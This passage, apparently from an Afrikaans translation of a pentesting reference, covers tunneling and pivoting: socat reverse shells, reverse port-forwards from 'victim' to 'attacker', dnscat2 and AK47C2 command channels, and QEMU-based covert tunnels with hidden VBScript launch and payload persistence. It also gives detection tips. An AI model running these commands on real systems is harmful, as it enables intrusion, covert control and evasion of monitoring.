OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### <span class="translation-source-anchor" id="ssl-socat-tunnel"></span>SSL Socat-tonnel

**/bin/sh-konsole**

Skep sertifikate aan albei kante: kliënt en bediener

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### <span class="translation-source-anchor" id="remote-port2port-1"></span>Afgeleë Port2Port

Koppel die plaaslike SSH-poort (22) aan poort 443 op die aanvaller se gasheer

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink is PuTTY se opdragreëlverbindingsnutsding, met SSH-aanstuuropsies soortgelyk aan `ssh`.<sup>[[22]](#references)</sup>

Gebruik hoofletter `-P` vir die SSH-poort. `-pw` word vir versoenbaarheid behou, maar stel die wagwoord in die proseslys bloot; verkies waar moontlik sleutelverifikasie of `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Aangesien hierdie binêre lêer op die slagoffer uitgevoer sal word en dit ’n SSH-kliënt is, maak die SSH-diens en -poort oop vir die terugverbinding; die volgende gebruik `-R` om ’n plaaslik toeganklike poort na die aanvaller se masjien aan te stuur.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Gebruik ’n konteks met die toestemmings wat die gasheer vereis wanneer jy aanhoudende `portproxy`-reëls skep of verander. Microsoft dokumenteer die `v4tov4`-vorme vir byvoeging, vertoon en verwydering wat hieronder gebruik word.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### <span class="translation-source-anchor" id="deploying-portproxy-through-a-scheduled-task"></span>Ontplooiing van `portproxy` deur ’n geskeduleerde taak

Wanneer administratiewe geloofsbriewe beskikbaar is, kan afgeleë uitvoering via Taakbeplanner ’n inheemse aanstuurreël installeer sonder om ’n toegewyde aflosprogram op te laai. Byvoorbeeld, [Impacket `atexec`](../windows-hardening/lateral-movement/atexec.md) kan ’n spilpunt op TCP/443 laat luister en die verbinding na ’n interne SMB-diens aanstuur.<sup>[[57]](#references)[[58]](#references)</sup>

```bash
atexec.py 'DOMAIN/USER:PASSWORD'@<PIVOT> \
  'netsh interface portproxy add v4tov4 listenport=443 connectaddress=10.0.12.101 connectport=445'
```

Die reël is aanhoudend, dus lys dit met `netsh interface portproxy show v4tov4` en verwyder dit uitdruklik ná toetsing. Onthou dat `portproxy` slegs aanstuur verskaf; die gasheermuur moet ook die luisterpoort toelaat.<sup>[[24]](#references)</sup>

## <span class="translation-source-anchor" id="source-gated-port-camouflage-with-windivert"></span>Bron-gefiltreerde poortvermomming met WinDivert

Met administratiewe toegang om ’n pakkettedrywer te laai, kan ’n Windows-inplanting sy luisteraar op ’n hoë plaaslike poort hou terwyl dit ’n bestaande dienspoort aan ’n gekose beheerder voorhou. In die gerapporteerde WinDivert-ontwerp het die inkomende filter **beide** die openbare TCP-bestemmingspoort en ’n opgestelde bron-IP-adres ooreengestem, die bestemming na die agterdeur se plaaslike luisteraar herlei en die uitgaande bronpoorte na die openbare dienspoort herlei. Anders as `netsh portproxy` of ’n algemene [PortBender-herleiding](../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md), laat hierdie filter die openbare poort beskikbaar vir die wettige diens vir ander bronadresse.<sup>[[68]](#references)</sup>

Die inplanting het herleide verbindings vir `0x11223344` nagegaan; slegs sessies wat daarmee ooreengestem het, het opdragverwerking bereik. Dit het sessies wat nie ooreenstem nie na die werklike diens op `127.0.0.1:<external_port>` aangestuur, so ’n verkeerde sneller hoef nie die diens te ontwrig nie. Hierdie patroon vereis die drywer, ’n interne luisteraar, bronfiltrering, **tweerigting-** poortherskrywing en ’n werkende terugvalroete; die herskrywing van slegs inkomende pakkies sou nie die verwagte eksterne poort in antwoorde behou nie.<sup>[[68]](#references)</sup>

## <span class="translation-source-anchor" id="socksoverrdp--proxifier"></span>SocksOverRDP en Proxifier

Jy moet **RDP-toegang tot die stelsel hê**.\
Laai af:

SocksOverRDP gebruik dinamiese virtuele afstandskanaal-kanale om ’n SOCKS5-verbinding oor ’n bestaande RDP-sessie te dra; die kliëntinprop luister op `127.0.0.1:1080`, terwyl die bedienerkomponent op die RDP-teiken loop.<sup>[[25]](#references)</sup>

1. [SocksOverRDP x64-binaries](https://github.com/nccgroup/SocksOverRDP/releases) - Hierdie nutsding gebruik `Dynamic Virtual Channels` (`DVC`) van die Remote Desktop Service-funksie van Windows. DVC is verantwoordelik vir **die tonneling van pakkies oor die RDP-verbinding**.
2. [Proxifier-draagbare binêre lêer](https://www.proxifier.com/download/#win-tab)

Laai op jou kliëntrekenaar **`SocksOverRDP-Plugin.dll`** soos volg:

```bash
# Load SocksOverRDP.dll using regsvr32.exe
C:\SocksOverRDP-x64> regsvr32.exe SocksOverRDP-Plugin.dll
```

Nou kan ons **koppel** aan die **slagoffer** oor **RDP** met **`mstsc.exe`**, en ons behoort ’n **boodskapvenster** te kry wat sê dat die **SocksOverRDP-inprop geaktiveer is**, en dat dit op **127.0.0.1:1080** sal **luister**.

**Koppel** via **RDP** en laai die `SocksOverRDP-Server.exe`-binêre lêer op na die slagoffermasjien en voer dit uit:

```
C:\SocksOverRDP-x64> SocksOverRDP-Server.exe
```

Bevestig nou op jou masjien (die aanvaller s’n) dat poort 1080 luister:

```
netstat -antb | findstr 1080
```

Nou kan jy [**Proxifier**](https://www.proxifier.com/) gebruik om die verkeer deur daardie poort te stuur.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="rdp-virtual-channel-hunting"></span>Soek na RDP-virtuelekanaalaktiwiteit

[`rdp2tcp`](../network-services-pentesting/pentesting-rdp.md#rdp-virtual-channel-tunneling) is nog ’n RDP-virtuelekanaaltonnel; die verstekkanaalnaam daarvan is `rdp2tcp`, alhoewel ’n operateur ’n ander naam kan kies.<sup>[[56]](#references)</sup> Die skep en sluiting van kanale word in `Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational` aangeteken as gebeurtenis-ID’s **132** en **148**. Soek na `rdp2tcp` en seldsame/ewekansige kanaalname, en vergelyk hulle dan met verwagte kanale soos `XPSRD`, `cliprdr` en `Microsoft::Windows::RDS::DisplayControl`.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="proxify-windows-gui-apps"></span>Stuur Windows-GUI-toepassings deur ’n instaanbediener

Jy kan Windows-GUI-toepassings deur ’n instaanbediener laat navigeer met [**Proxifier**](https://www.proxifier.com/).<sup>[[26]](#references)</sup>\
Voeg die IP-adres en poort van die SOCKS-bediener by onder **Profile -> Proxy Servers** .\
Voeg die naam van die program wat deur ’n instaanbediener gestuur moet word, en die verbindings na die IP’s wat jy deur die instaanbediener wil stuur, by onder **Profile -> Proxification Rules** ; Proxifier-reëls kan met toepassings, teikengashere en poorte ooreenstem.<sup>[[27]](#references)</sup>

## <span class="translation-source-anchor" id="tunnel-through-an-ntlm-proxy"></span>Tonnel deur ’n NTLM-instaanbediener

Die voorheen genoemde hulpmiddel, **Rpivot**, kan deur ’n instaanbediener wat NTLM-verifikasie vereis, herlei. **OpenVPN** kan ook deur so ’n bediener roeteer wanneer dit met ’n verifikasielêer en die NTLMv2-metode opgestel is; dit is instaanbedienerdeurroetering, nie ’n omseiling van instaanbedienerverifikasie nie.<sup>[[20]](#references)[[28]](#references)</sup>

```bash
http-proxy <proxy_ip> 8080 <file_with_creds> ntlm2
```

### Cntlm

[http://cntlm.sourceforge.net/](http://cntlm.sourceforge.net/)

Cntlm verifieer by stroomop-NTLM-instaanbedieners, stel plaaslike luisteraars beskikbaar en kan ’n plaaslike tonnelpoort aan ’n bestemmingdiens koppel; kliënte kan dan daardie plaaslike poort gebruik.<sup>[[29]](#references)</sup>\
Byvoorbeeld, daardie aanstuurpoort 443

```
Username Alice
Password P@ssw0rd
Domain CONTOSO.COM
Proxy 10.0.0.10:8080
Tunnel 2222:<attackers_machine>:443
```

As jy byvoorbeeld die **SSH** -diens op die slagoffermasjien instel om op poort 443 te luister, kan jy daaraan koppel deur die aanvaller se poort 2222.<sup>[[29]](#references)</sup>\
Jy kan ook ’n **meterpreter** gebruik wat aan localhost:443 koppel terwyl die aanvaller op poort 2222 luister.<sup>[[29]](#references)</sup>

## YARP

YARP (Yet Another Reverse Proxy) is Microsoft se .NET-gereedskapstel vir omgekeerde instaanbedieners. Jy kan dit hier vind: [https://github.com/microsoft/reverse-proxy](https://github.com/microsoft/reverse-proxy).<sup>[[30]](#references)</sup>

## <span class="translation-source-anchor" id="dns-tunneling"></span>DNS-tonneling

### <span class="translation-source-anchor" id="iodine"></span>Jodium

[https://code.kryo.se/iodine/](https://code.kryo.se/iodine/)

Iodine skep ’n IPv4-tonnel deur DNS-navrae en gebruik TUN-koppelvlakke; die gedokumenteerde opstelling vereis die nodige voorregte om daardie koppelvlakke aan albei kante te skep.<sup>[[31]](#references)</sup>

```
attacker> iodined -f -c -P P@ssw0rd 1.1.1.1 tunneldomain.com
victim> iodine -f -P P@ssw0rd tunneldomain.com -r
#You can see the victim at 1.1.1.2
```

DNS-vervoer het meer oorhoofse koste as direkte TCP en is tipies stadig; jy kan ’n saamgepersde SSH-verbinding deur hierdie tonnel skep deur die volgende te gebruik:<sup>[[31]](#references)</sup>

```
ssh <user>@1.1.1.2 -C -c blowfish-cbc,arcfour -o CompressionLevel=9 -D 1080
```

### DNSCat2

[**Laai dit hier af**](https://github.com/iagox86/dnscat2).

Dnscat2 stel ’n geënkripteerde bevel-en-beheerkanaal deur DNS op; die bediener- en kliëntopdragte hieronder volg die gedokumenteerde gebruik daarvan.<sup>[[32]](#references)</sup>

As jy eerder ’n opname van **ongeënkripteerde DNSCat-eksfiltrasie** het, sien [DNSCat-PCAP-dekodering en stroomherwinning](../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/dnscat-exfiltration.md). Daardie forensiese werkvloei het ander voorvereistes as die opstel van ’n geënkripteerde tonnel.

```bash
attacker> ruby ./dnscat2.rb tunneldomain.com
victim> ./dnscat2 tunneldomain.com

# If using it in an internal network for a CTF:
attacker> ruby dnscat2.rb --dns host=10.10.10.10,port=53,domain=mydomain.local --no-cache
victim> ./dnscat2 --dns host=10.10.10.10,port=5353
```

#### **In PowerShell**

Jy kan [**dnscat2-powershell**](https://github.com/lukebaggett/dnscat2-powershell) gebruik om ’n dnscat2-kliënt in PowerShell te laat loop; die README dokumenteer die `Start-Dnscat2`-parameters wat hieronder gewys word.<sup>[[33]](#references)</sup>

```
Import-Module .\dnscat2.ps1
Start-Dnscat2 -DNSserver 10.10.10.10 -Domain mydomain.local -PreSharedSecret somesecret -Exec cmd
```

#### <span class="translation-source-anchor" id="port-forwarding-with-dnscat"></span>**Poortaanstuur met dnscat**

Dnscat2 se interaktiewe `listen`-opdrag koppel ’n plaaslike luisteraar aan ’n afgeleë gasheer en poort.<sup>[[32]](#references)</sup>

```bash
session -i <sessions_id>
listen [lhost:]lport rhost:rport #Ex: listen 127.0.0.1:8080 10.0.0.20:80, this bind 8080port in attacker host
```

#### <span class="translation-source-anchor" id="change-proxychains-dns"></span>Verander proxychains-DNS

Proxychains-ng haak by dinamies gekoppelde TCP-verbindings in en kan nie UDP of ICMP vervoer nie; DNS-instaanbediening is konfigureerbaar, dus ondersoek die geïnstalleerde `proxychains.conf` en resolverhulptoepassing eerder as om ’n vaste openbare resolver te aanvaar. Ouer `proxyresolv`-skrifte stel `PROXY_DNS_SERVER` beskikbaar om die resolver te kies; gebruik ’n resolver wat vanaf die springpunt bereikbaar is wanneer interne name vereis word.<sup>[[34]](#references)[[35]](#references)</sup>

## <span class="translation-source-anchor" id="tunnels-in-go"></span>Tonnels in Go

[https://github.com/hotnops/gtunnel](https://github.com/hotnops/gtunnel)

### <span class="translation-source-anchor" id="custom-dns-txt--http-json-c2-ak47c2"></span>Pasgemaakte DNS TXT / HTTP JSON C2 (AK47C2)

Die Storm-2603-akteur het ’n **dubbelkanaal-C2 (“AK47C2”)** geskep wat *slegs* uitgaande **DNS** - en **gewone HTTP POST** -verkeer misbruik – twee protokolle wat selde op korporatiewe netwerke geblokkeer word.<sup>[[2]](#references)</sup>

1. **DNS-modus (AK47DNS)**
   • Genereer ’n ewekansige SessionID van 5 karakters (bv. `H4T14`).  
   • Voeg `1` vooraan vir *taakversoeke* of `2` vir *resultate* , en voeg verskillende velde (vlae, SessionID, rekenaarnaam) saam.  
   • Elke veld word **XOR-geënkripteer met die ASCII-sleutel `VHBD@H`**, heksadesimaal geënkodeer en met punte aanmekaargevoeg – en eindig uiteindelik met die aanvallerbeheerde domein:

   ```text
   <1|2><SessionID>.a<SessionID>.<Computer>.update.updatemicfosoft.com
   ```

   • Versoeke gebruik `DnsQuery()` vir **TXT** - (en terugval-) **MG**-rekords.  
   • Wanneer die antwoord 0xFF grepe oorskry, **fragmenteer** die agterdeur die data in stukke van 63 grepe en voeg die merkers in:
     `s<SessionID>t<TOTAL>p<POS>` sodat die C2-bediener hulle kan herrangskik.

2. **HTTP-modus (AK47HTTP)**
   • Bou ’n JSON-omhulsel:
   ```json
   {"cmd":"","cmd_id":"","fqdn":"<host>","result":"","type":"task"}
   ```
   • Die hele blok word met XOR-`VHBD@H` geënkripteer → na heksadesimaal omgeskakel → as die inhoud van ’n **`POST /`** met die kopskrif `Content-Type: text/plain` gestuur.
   • Die antwoord volg dieselfde enkodering, en die `cmd`-veld word uitgevoer met `cmd.exe /c <command> 2>&1`.

Aantekeninge vir die blou span
• Soek na ongewone **TXT-navrae** waarvan die eerste etiket lang heksadesimale data bevat en wat altyd op een seldsame domein eindig.  
• ’n Konstante XOR-sleutel gevolg deur ASCII-heksadesimale data is maklik om met YARA op te spoor: `6?56484244?484` (`VHBD@H` in heksadesimale vorm).  
• Merk vir HTTP POST-inhoud wat text/plain is en uitsluitlik uit heksadesimale data bestaan waarvan die lengte ’n veelvoud van twee grepe is.

{{#note}}
Die kanaal hou elke subdomeinetiket binne die DNS-limiet van 63 oktette, maar blote protokolnakoming maak dit nie onopvallend nie; seldsame domeine, lang heksadesimale etikette en die navraagvolume bly opspoorbare seine.<sup>[[2]](#references)[[36]](#references)</sup>
{{#endnote}}

## <span class="translation-source-anchor" id="icmp-tunneling"></span>ICMP-tonneling

### <span class="translation-source-anchor" id="hans"></span>Hulle

[https://github.com/friedrich/hans](https://github.com/friedrich/hans)\
[https://github.com/albertzak/hanstunnel](https://github.com/albertzak/hanstunnel)

Hans dokumenteer ’n IPv4-oor-ICMP-tonnel wat ’n TUN-toestel en ICMP-eggo-versoeke gebruik; die opstelling vereis voldoende voorregte om die koppelvlak te skep.<sup>[[37]](#references)</sup>

```bash
./hans -v -f -s 1.1.1.1 -p P@ssw0rd #Start listening (1.1.1.1 is IP of the new vpn connection)
./hans -f -c <server_ip> -p P@ssw0rd -v
ping 1.1.1.100 #After a successful connection, the victim will be in the 1.1.1.100
```

### ptunnel-ng

[**Laai dit hier af**](https://github.com/utoni/ptunnel-ng.git).

ptunnel-ng vervoer TCP-verbindings oor ICMP en gebruik die `-p`-, `-l`-, `-r`- en `-R`-opsies hieronder vir onderskeidelik die instaanbediener, plaaslike luisteraar, bestemmingsgasheer en bestemmingspoort.<sup>[[38]](#references)</sup>

```bash
# Generate it
sudo ./autogen.sh

# Server -- victim (needs to be able to receive ICMP)
sudo ptunnel-ng
# Client - Attacker
sudo ptunnel-ng -p <server_ip> -l <listen_port> -r <dest_ip> -R <dest_port>
# Try to connect with SSH through ICMP tunnel
ssh -p 2222 -l user 127.0.0.1
# Create a socks proxy through the SSH connection through the ICMP tunnel
ssh -D 9050 -p 2222 -l user 127.0.0.1
```

## ngrok

[**ngrok**](https://ngrok.com/) is ’n agent waarmee plaaslike netwerkdienste deur ’n veilige tonnel aanlyn beskikbaar gestel kan word; sy CLI dokumenteer HTTP-, TCP- en lêer-URL-eindpunte, en die gedrukte eindpuntgasheernaam kan volgens die eindpunt en rekening verskil.<sup>[[39]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Installasie

- Skep ’n rekening: https://ngrok.com/signup
- Laai die kliënt af:

```bash
tar xvzf ~/Downloads/ngrok-v3-stable-linux-amd64.tgz -C /usr/local/bin
chmod a+x ./ngrok
# Init configuration, with your token
./ngrok config edit
```

### <span class="translation-source-anchor" id="basic-usages"></span>Basiese gebruike

**Dokumentasie:** [https://ngrok.com/docs/getting-started/](https://ngrok.com/docs/getting-started/).

_Die agent ondersteun ook verifikasie- en TLS-opsies wanneer nodig.<sup>[[39]](#references)</sup>_

#### <span class="translation-source-anchor" id="tunneling-tcp"></span>TCP-tonneling

```bash
# Pointing to 0.0.0.0:4444
./ngrok tcp 4444
# Example of resulting link: 0.tcp.ngrok.io:12345
# Listen (example): nc -nvlp 4444
# Remote connect (example): nc $(dig +short 0.tcp.ngrok.io) 12345
```

#### <span class="translation-source-anchor" id="exposing-files-with-http"></span>Stel lêers via HTTP beskikbaar

```bash
./ngrok http file:///tmp/httpbin/
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
```

#### <span class="translation-source-anchor" id="sniffing-http-calls"></span>Snuif HTTP-oproepe uit

_Nuttig vir XSS, SSRF, SSTI ..._\
Die selfstandige agent stel sy HTTP-inspeksiekoppelvlak by verstek beskikbaar by `http://127.0.0.1:4040`; die koppelvlak is vir HTTP-verkeer.<sup>[[40]](#references)</sup>

#### <span class="translation-source-anchor" id="tunneling-internal-http-service"></span>Tonnelering van ’n interne HTTP-diens

Die `--host-header=rewrite`-opsie herskryf die stroomop-HTTP-`Host`-kopskrif om by die plaaslike diens te pas.<sup>[[41]](#references)</sup>

```bash
./ngrok http localhost:8080 --host-header=rewrite
# Example of resulting link: https://abcd-1-2-3-4.ngrok.io/
# With basic auth
./ngrok http localhost:8080 --host-header=rewrite --auth="myuser:mysuperpassword"
```

#### <span class="translation-source-anchor" id="ngrokyaml-simple-configuration-example"></span>Eenvoudige konfigurasievoorbeeld vir ngrok.yaml

Dit gebruik ngrok Agent Config v2; benoemde tonnels gebruik `proto` en `addr` en word met `ngrok start` begin.<sup>[[42]](#references)</sup> Dit maak 3 tonnels oop:

- 2 TCP
- 1 HTTP met statiese lêers wat vanuit /tmp/httpbin/ beskikbaar gestel word

```yaml
version: 2
tunnels:
  mytcp:
    addr: 4444
    proto: tcp
  anothertcp:
    addr: 5555
    proto: tcp
  httpstatic:
    proto: http
    addr: file:///tmp/httpbin/
```

## <span class="translation-source-anchor" id="microsoft-dev-tunnels"></span>Microsoft-ontwikkelaartonnels

Microsoft Dev Tunnels kan ’n plaaslike diens wat deur TCP ondersteun word, via Microsoft se aflosinfrastruktuur publiseer. Die gasheer-CLI skep ’n uitgaande tonnel, terwyl `devtunnel connect` die gehuisveste poort aan die kliëntkant herskep; tonnels vereis by verstek verifikasie, tensy toegangbeheer doelbewus verslap word.<sup>[[55]](#references)[[58]](#references)</sup>

```bash
# Compromised/pivot host: publish its local RDP service
# Save the tunnel ID printed by this command
devtunnel host -p 3389

# Operator host: authenticate as an authorized tunnel user and create
# a local 127.0.0.1:3389 forward to the hosted port
devtunnel connect <TUNNEL_ID>
xfreerdp /u:<USER> /v:127.0.0.1:3389
```

Dit kan RDP blootstel via `*.devtunnels.ms` sonder om ’n nuwe inkomende luisteraar op die omtrek oop te stel. Dit kan ook saam met ’n RDP-virtuelekanaaltonnel soos `rdp2tcp` gebruik word, wat die RDP-sessie in ’n tweede-fase-springpunt vir arbitrêre TCP-verkeer omskep.<sup>[[58]](#references)</sup>

Soek na korrelasies tussen die uitvoering van die Dev Tunnels CLI, DNS/TLS-verkeer na `*.devtunnels.ms` en onverwagte RDP-virtuelekanaalgebeurtenisse. ’n Geënkripteerde tonnel is nie onskadelik bloot omdat dit ’n Microsoft-beheerde aflos gebruik nie.<sup>[[58]](#references)</sup>

## <span class="translation-source-anchor" id="cloudflared-cloudflare-tunnel"></span>Cloudflared (Cloudflare-tonnel)

Cloudflare Tunnel se `cloudflared`-koppelaar vestig uitgaande verbindings; gepubliseerde toepassings kan HTTP, HTTPS, TCP, SSH en RDP roeteer, terwyl vinnige tonnels vir HTTP-ontwikkeling bedoel is.<sup>[[43]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="quick-tunnel-one-liner"></span>Eenreël-opdrag vir ’n vinnige tonnel

```bash
# Expose a local web service listening on 8080
cloudflared tunnel --url http://localhost:8080
# => Generates https://<random>.trycloudflare.com that forwards to 127.0.0.1:8080
```

### <span class="translation-source-anchor" id="socks5-origin-legacy-mode"></span>SOCKS5-oorsprong (verouderde modus)

Die verouderde `--socks5`-vlag vertel `cloudflared` dat die plaaslike oorsprong SOCKS5 praat; dit skep nie ’n plaaslike SOCKS5-luisteraar nie. Vir ’n bestuurde tonnel stel `originRequest.proxyType: socks` SOCKS5-oorspronghantering in.<sup>[[44]](#references)</sup>

```bash
# Expose a local SOCKS5-speaking origin (legacy syntax)
cloudflared tunnel --url socks5://localhost:1080 --socks5
```

### <span class="translation-source-anchor" id="persistent-tunnels-with-dns"></span>Aanhoudende tonnels met DNS

Die plaaslik bestuurde tonnelkonfigurasie gebruik die kleinletter-sleutels `tunnel`, `credentials-file` en `url`, soos hieronder getoon.<sup>[[46]](#references)</sup>

```bash
cloudflared tunnel create mytunnel
cloudflared tunnel route dns mytunnel internal.example.com
# config.yml
tunnel: <TUNNEL-UUID>
credentials-file: /root/.cloudflared/<TUNNEL-UUID>.json
url: http://127.0.0.1:8000
```

Begin die koppelaar:

```bash
cloudflared tunnel run mytunnel
```

Die koppelaar vestig uitgaande verbindings en onderhandel by verstek QUIC, met terugval na HTTP/2; moenie aanvaar dat elke ontplooiing TCP/443 gebruik nie. Begin dit met slegs die regte wat jou ontplooiing vereis.<sup>[[43]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="frp-fast-reverse-proxy"></span>FRP (Vinnige omgekeerde instaanbediener)

[`frp`](https://github.com/fatedier/frp) is ’n Go-omgekeerde instaanbediener wat **TCP, UDP, HTTP/S, STCP/SUDP, TCPMUX en XTCP** ondersteun. XTCP gebruik P2P-gatponsing, waarvan die sukses van NAT afhang. Vanaf **v0.53.0** kan dit as ’n **SSH-tonnelpoort** optree, sodat ’n teikengasheer die standaard OpenSSH-kliënt kan gebruik sonder ’n `frpc`-binêre lêer.<sup>[[48]](#references)[[49]](#references)[[50]](#references)</sup>

### <span class="translation-source-anchor" id="classic-reverse-tcp-tunnel"></span>Klassieke omgekeerde TCP-tonnel

```bash
# Attacker / server
./frps -c frps.toml            # listens on 0.0.0.0:7000

# Victim
./frpc -c frpc.toml            # will expose 127.0.0.1:3389 on frps:5000

# frpc.toml
serverAddr = "attacker_ip"
serverPort = 7000

[[proxies]]
name       = "rdp"
type       = "tcp"
localIP    = "127.0.0.1"
localPort  = 3389
remotePort = 5000
```

### <span class="translation-source-anchor" id="using-the-new-ssh-gateway-no-frpc-binary"></span>Gebruik van die nuwe SSH-poort (geen frpc-binêre lêer nie)

```bash
# On frps (attacker)
sshTunnelGateway.bindPort = 2200   # add to frps.toml
./frps -c frps.toml

# On victim (OpenSSH client only)
ssh -R :80:127.0.0.1:8080 v0@attacker_ip -p 2200 tcp --proxy_name web --remote_port 9000
```

Die opdrag hierbo publiseer die slagoffer se poort **8080** as **attacker_ip:9000** met die standaard OpenSSH-kliënt, terwyl `frps` die poort verskaf.<sup>[[50]](#references)</sup>

## <span class="translation-source-anchor" id="stun-assisted-udp-back-connects"></span>UDP-terugverbindings met STUN-bystand

STUN-bindingversoeke wat vanaf ’n UDP-sok gestuur word, kan die sok se bedienerrefleksiewe IP-adres en poort openbaar, terwyl periodieke verkeer die NAT-binding lewend hou. ’n Openbare STUN-bediener is nie ’n aflos vir arbitrêre beheerpakkette nie.<sup>[[60]](#references)</sup> ’n Ontwerp vir terugverbinding wat ontleed is, het dieselfde UDP-sok vir ’n kort beheerdatagram behou, en daarna ’n *afsonderlike uitgaande TCP-verbinding* gebruik om opdragte te haal en uit te voer nadat die sneller ontvang is.<sup>[[59]](#references)</sup>

Om die beheerder se UDP-pakket te ontvang, moet ’n ontwerp steeds die kartering met daardie beheerder deel en aan die NAT se filterbeleid voldoen. Adres- of poortafhanklike filtering kan antwoorde van die STUN-bediener aanvaar, maar pakkette van ’n ander eindpunt laat val.<sup>[[60]](#references)[[61]](#references)</sup> Die rendezvous-pad van die ontlede agterdeur is nie geverifieer nie, dus bewys suksesvolle STUN-antwoorde op hul eie nie dat die beheerkanaal daarvan bereikbaar is nie.<sup>[[59]](#references)</sup> Vir ’n afsonderlike protokol met uitdruklike rendezvous en ’n terugval na ’n aflos, sien [NAT-deurkruising vir PPPP-kameras](../network-services-pentesting/32100-udp-pentesting-pppp-cs2-p2p-cameras.md#nat-traversal-and-transport).

## <span class="translation-source-anchor" id="covert-vm-based-tunnels-with-qemu"></span>Verborge VM-gebaseerde tonnels met QEMU

QEMU se gebruikersmodus-netwerkfunksie vereis nie wortel- of administrateurvoorregte vir die virtuele netwerk nie, en `-netdev user,hostfwd=...` stuur TCP-, UDP-, of UNIX-verbindings van die gasheer na die gasstelsel deur.<sup>[[51]](#references)</sup> TrustedSec het ’n Tiny Core-QEMU-VM en ’n poging tot ’n omgekeerde SSH-tonnel gedokumenteer in ’n voorval waar gasheergesentreerde EDR aktiwiteit binne die gasstelsel kon miskyk.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-one-liner"></span>Vinnige eenreëlopdrag

```powershell
# Windows victim (user-mode networking; no TAP driver is needed for this example)
qemu-system-x86_64.exe ^
   -m 256M ^
   -drive file=tc.qcow2,if=ide ^
   -netdev user,id=n0,hostfwd=tcp::2222-:22 ^
   -device e1000,netdev=n0 ^
   -nographic
```

• Die opdrag hierbo begin ’n **Tiny Core Linux** -gasstelsel met 256 MiB gasstelselgeheue en ’n qcow2-skyfbeeld; die skyfbeeld is nie ’n skyf in RAM nie.
• Poort **2222/tcp** op die Windows-gasheer word deursigtig aangestuur na **22/tcp** binne die gasstelsel.  
• Vanuit die aanvaller se oogpunt stel die teiken bloot poort 2222 bloot; enige pakkette wat dit bereik, word deur die SSH-bediener wat in die VM loop, hanteer.

### <span class="translation-source-anchor" id="launching-stealthily-through-vbscript"></span>Stealthy bekendstelling deur VBScript

TrustedSec het VBS-gedrewe QEMU-bekendstellings en Tiny Core-beelde waargeneem in die voorval waarna hierbo verwys word.<sup>[[1]](#references)</sup>

```vb
' update.vbs – lived in C:\ProgramData\update
Set o = CreateObject("Wscript.Shell")
o.Run "stl.exe -m 256M -drive file=tc.qcow2,if=ide -netdev user,id=n0,hostfwd=tcp::2222-:22", 0
```

As die skrip met `cscript.exe //B update.vbs` uitgevoer word, bly die venster versteek.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="in-guest-persistence"></span>Volharding binne die gasstelsel

Die genoemde voorval beskryf volharding in die staatlose Tiny Core-gasstelsel deur middel van `/opt/bootlocal.sh` en `/opt/filetool.lst`:<sup>[[1]](#references)</sup>

1. Plaas loonvrag in `/opt/123.out`  
2. Voeg by `/opt/bootlocal.sh`:

   ```sh
   while ! ping -c1 45.77.4.101; do sleep 2; done
   /opt/123.out
   ```

3. Voeg `home/tc` en `opt` by `/opt/filetool.lst` sodat die loonvrag met afskakeling in `mydata.tgz` verpak word.

### <span class="translation-source-anchor" id="telemetry-considerations"></span>Telemetrie-oorwegings

• Die gasheer stel steeds die QEMU-proses, qcow2-beeld en enige gasheeraangestuurde luisteraar bloot.
• Skanderings van slegs gasheerprosesse inspekteer moontlik nie gasstelselprosesse nie, maar virtualisering waarborg nie ontduiking nie; netwerk-, QEMU- en beeldtelemetrie kan dit steeds blootlê.<sup>[[1]](#references)[[51]](#references)</sup>

### <span class="translation-source-anchor" id="defender-tips"></span>Wenke vir verdedigers

• Stel ’n waarskuwing op vir **onverwagte QEMU-/VirtualBox-/KVM-binêre lêers** in paaie waarop gebruikers kan skryf.  
• Blokkeer uitgaande verbindings wat van `qemu-system*.exe` afkomstig is.  
• Soek na ongewone luisterpoorte (2222, 10022, …) wat onmiddellik ná ’n QEMU-bekendstelling bind.

